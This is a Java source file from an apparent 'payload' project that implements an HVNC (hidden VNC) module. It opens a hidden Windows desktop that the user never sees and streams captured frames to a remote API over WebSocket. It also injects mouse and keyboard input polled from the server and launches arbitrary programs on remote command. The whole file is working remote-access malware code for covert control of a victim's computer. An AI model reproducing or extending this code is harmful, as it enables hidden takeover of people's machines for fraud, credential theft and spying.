package dev.jbootstrap.payload.hvnc;

import java.util.concurrent.atomic.AtomicReference;

import dev.jbootstrap.payload.api.ApiClient;
import dev.jbootstrap.payload.api.ApiConfig;
import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.PayloadSession;
import dev.jbootstrap.payload.hvnc.rdk.RdkAgentLauncher;
import dev.jbootstrap.payload.hvnc.rdk.RdkPlatformPeer;
import dev.jbootstrap.payload.install.InstallHome;

/**
 * HVNC: hidden Win32 Desktop → capture → WebSocket uplink.
 * User's visible desktop is untouched (no SwitchDesktop).
 */
public final class HvncSession {

    private static volatile HvncSession active;

    private final String clientId;
    private volatile boolean running;
    private HiddenDesktop desktop;
    private HiddenShell shell;
    private HvncMediaSocket media;
    private final boolean rdkMedia = ApiConfig.rdkEnabled();
    /** When false, video/input use {@link HvncMediaSocket} + panel JPEG/WS (Node agent off). */
    private boolean legacyTransport = true;
    private RdkPlatformPeer rdkPeer;
    private RdkAgentLauncher rdkAgent;
    private HiddenDesktopInput desktopInput;
    private final AtomicReference<Frame> pending = new AtomicReference<>();
    private volatile long lastCaptureWarnMs;
    private volatile String lastCaptureWarnMsg;

    private record Frame(byte[] jpeg, int width, int height) {}

    private static String trimForAck(String resolved) {
        if (resolved.length() <= 160) {
            return resolved;
        }
        return resolved.substring(0, 157) + "...";
    }

    private HvncSession(String clientId) {
        this.clientId = clientId;
    }

    public static synchronized boolean isActive() {
        return active != null && active.running;
    }

    public static synchronized void stop() {
        if (active != null) {
            active.running = false;
            if (active.rdkAgent != null) {
                active.rdkAgent.stop();
                active.rdkAgent = null;
            }
            if (active.rdkPeer != null) {
                active.rdkPeer.stop();
                active.rdkPeer = null;
            }
            if (active.media != null) {
                active.media.stop();
            }
            if (active.shell != null) {
                try {
                    active.shell.stop();
                } catch (Exception ignored) {
                    /* ignore */
                }
                active.shell = null;
            }
            if (active.desktop != null) {
                try {
                    active.desktop.close();
                } catch (Exception ignored) {
                    /* ignore */
                }
                active.desktop = null;
            }
            active = null;
        }
        HvncMediaSocket.stopGlobal();
    }

    public static void handleStart(String commandId, boolean launchExplorer) {
        String clientId = PayloadSession.clientId();
        if (clientId == null || clientId.isBlank()) {
            ApiClient.ackCommand("", commandId, false, "no clientId");
            return;
        }
        if (!HiddenDesktop.isWindows()) {
            ApiClient.ackCommand(clientId, commandId, false, "HVNC requires Windows");
            return;
        }
        if (isActive()) {
            ApiClient.ackCommand(clientId, commandId, false, "hvnc already active");
            return;
        }

        try {
            HiddenDesktop desk = new HiddenDesktop();
            desk.open();

            HvncSession session = new HvncSession(clientId);
            session.desktop = desk;
            // Synthetic shell (wallpaper + taskbar) — explorer on alt desktop is unreliable on Win10/11.
            session.shell = HiddenShell.start(desk);
            if (launchExplorer) {
                session.shell.scheduleLaunch("explorer");
            }
            session.running = true;
            synchronized (HvncSession.class) {
                active = session;
            }

            ApiClient.postHvncConsent(clientId, true, "hidden desktop started");
            if (session.rdkMedia) {
                session.desktopInput = new HiddenDesktopInput(desk);
                session.rdkAgent = new RdkAgentLauncher();
                int bridgePort = session.rdkAgent.start(clientId);
                if (bridgePort > 0) {
                    session.rdkPeer = new RdkPlatformPeer(bridgePort);
                    session.rdkPeer.bindInput(session.desktopInput);
                    session.rdkPeer.start();
                    session.legacyTransport = false;
                    DevLog.info("rdk", "node agent + platform bridge — relay transport");
                } else {
                    session.rdkAgent = null;
                    session.media = HvncMediaSocket.start(clientId);
                    session.legacyTransport = true;
                    DevLog.warn("rdk", "fallback to legacy media transport (need node + "
                            + InstallHome.home().resolve("rdk").resolve("run.mjs") + ")");
                }
            } else {
                session.media = HvncMediaSocket.start(clientId);
                session.legacyTransport = true;
            }
            session.startWorkers();
            ApiClient.ackCommand(clientId, commandId, true, "hvnc started");
            ApiClient.event(clientId, "cmd", "hvnc: started");
            DevLog.info("hvnc", "session started desktop=" + HiddenDesktop.DESKTOP_NAME);
        } catch (Exception e) {
            stop();
            ApiClient.ackCommand(clientId, commandId, false, e.getMessage());
            DevLog.error("hvnc", "start: " + e.getMessage());
        }
    }

    public static void handleStop(String commandId) {
        String clientId = PayloadSession.clientId();
        stop();
        if (clientId != null) {
            ApiClient.postHvncConsent(clientId, false, "stopped");
            ApiClient.ackCommand(clientId, commandId, true, "hvnc stopped");
            ApiClient.event(clientId, "cmd", "hvnc: stopped");
        }
    }

    public static void handleLaunch(String commandId, String targetPath) {
        String clientId = PayloadSession.clientId();
        if (!isActive() || active == null || active.desktop == null) {
            ApiClient.ackCommand(clientId, commandId, false, "hvnc not active");
            return;
        }
        try {
            String cmd = targetPath == null || targetPath.isBlank() ? "cmd" : targetPath.trim();
            String resolved = HvncApps.resolve(cmd);
            boolean queued = active.shell != null && active.shell.scheduleLaunch(cmd);
            boolean ok = queued;
            if (!ok && active.desktop != null) {
                ok = active.desktop.launchResolved(cmd);
            }
            if (ok) {
                DevLog.info("hvnc", "launch ok: " + cmd + " viaShell=" + queued);
                ApiClient.ackCommand(clientId, commandId, true, "launched: " + cmd);
            } else {
                String detail = resolved == null || resolved.isBlank()
                        ? "unknown target: " + cmd
                        : "CreateProcess failed: " + trimForAck(resolved);
                DevLog.warn("hvnc", "launch fail: " + detail);
                ApiClient.ackCommand(clientId, commandId, false, detail);
            }
        } catch (Exception e) {
            ApiClient.ackCommand(clientId, commandId, false, e.getMessage());
            DevLog.error("hvnc", "launch: " + e.getMessage());
        }
    }

    private void startWorkers() {
        Thread cap = new Thread(this::captureLoop, "hvnc-capture");
        cap.setDaemon(true);
        cap.start();
        if (legacyTransport) {
            Thread up = new Thread(this::uploadLoop, "hvnc-upload");
            up.setDaemon(true);
            up.start();
            Thread inp = new Thread(this::inputLoop, "hvnc-input");
            inp.setDaemon(true);
            inp.start();
        }
    }

    private void captureLoop() {
        try {
            HiddenDesktopCapture capture = new HiddenDesktopCapture(desktop, 1280, 0.70f);
            final boolean wantJpeg = legacyTransport;
            while (running) {
                long t0 = System.nanoTime();
                try {
                    HiddenDesktopCapture.CapturedFrame frame = capture.capture(wantJpeg);
                    if (rdkPeer != null && frame.rgba() != null) {
                        rdkPeer.pushFrame(frame.rgba(), frame.width(), frame.height());
                    }
                    if (wantJpeg && frame.jpeg() != null) {
                        pending.set(new Frame(frame.jpeg(), frame.width(), frame.height()));
                    }
                } catch (Exception e) {
                    String msg = e.getMessage() == null ? e.getClass().getSimpleName() : e.getMessage();
                    long now = System.currentTimeMillis();
                    if (!msg.equals(lastCaptureWarnMsg) || now - lastCaptureWarnMs > 15_000) {
                        lastCaptureWarnMsg = msg;
                        lastCaptureWarnMs = now;
                        DevLog.warn("hvnc", "capture: " + msg
                                + " (need agent build 1.0.49-hvnc-cap3 — stop old java and restart jar)");
                    }
                }
                long spentMs = (System.nanoTime() - t0) / 1_000_000L;
                long budgetMs = legacyTransport ? 40 : 33;
                Thread.sleep(Math.max(1, budgetMs - spentMs));
            }
        } catch (Exception e) {
            DevLog.error("hvnc", "capture fatal: " + e.getMessage());
            stop();
        }
    }

    private void uploadLoop() {
        while (running) {
            try {
                Frame f = pending.getAndSet(null);
                if (f == null) {
                    Thread.sleep(10);
                    continue;
                }
                HvncMediaSocket m = media;
                boolean viaWs = m != null && m.isOpen() && m.sendVideo(f.jpeg(), f.width(), f.height());
                if (!viaWs) {
                    ApiClient.postHvncFrame(clientId, f.jpeg(), f.width(), f.height());
                }
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            } catch (Exception e) {
                DevLog.warn("hvnc", "upload: " + e.getMessage());
            }
        }
    }

    private void inputLoop() {
        try {
            HiddenDesktopInput input = new HiddenDesktopInput(desktop);
            while (running) {
                for (ApiClient.HvncInputEvent ev : ApiClient.pollHvncInput(clientId)) {
                    input.apply(
                            ev.type(),
                            ev.x(),
                            ev.y(),
                            ev.button(),
                            ev.keyCode(),
                            ev.key(),
                            ev.wheel(),
                            ev.text());
                }
                Thread.sleep(8);
            }
        } catch (Exception e) {
            DevLog.error("hvnc", "input: " + e.getMessage());
        }
    }
}
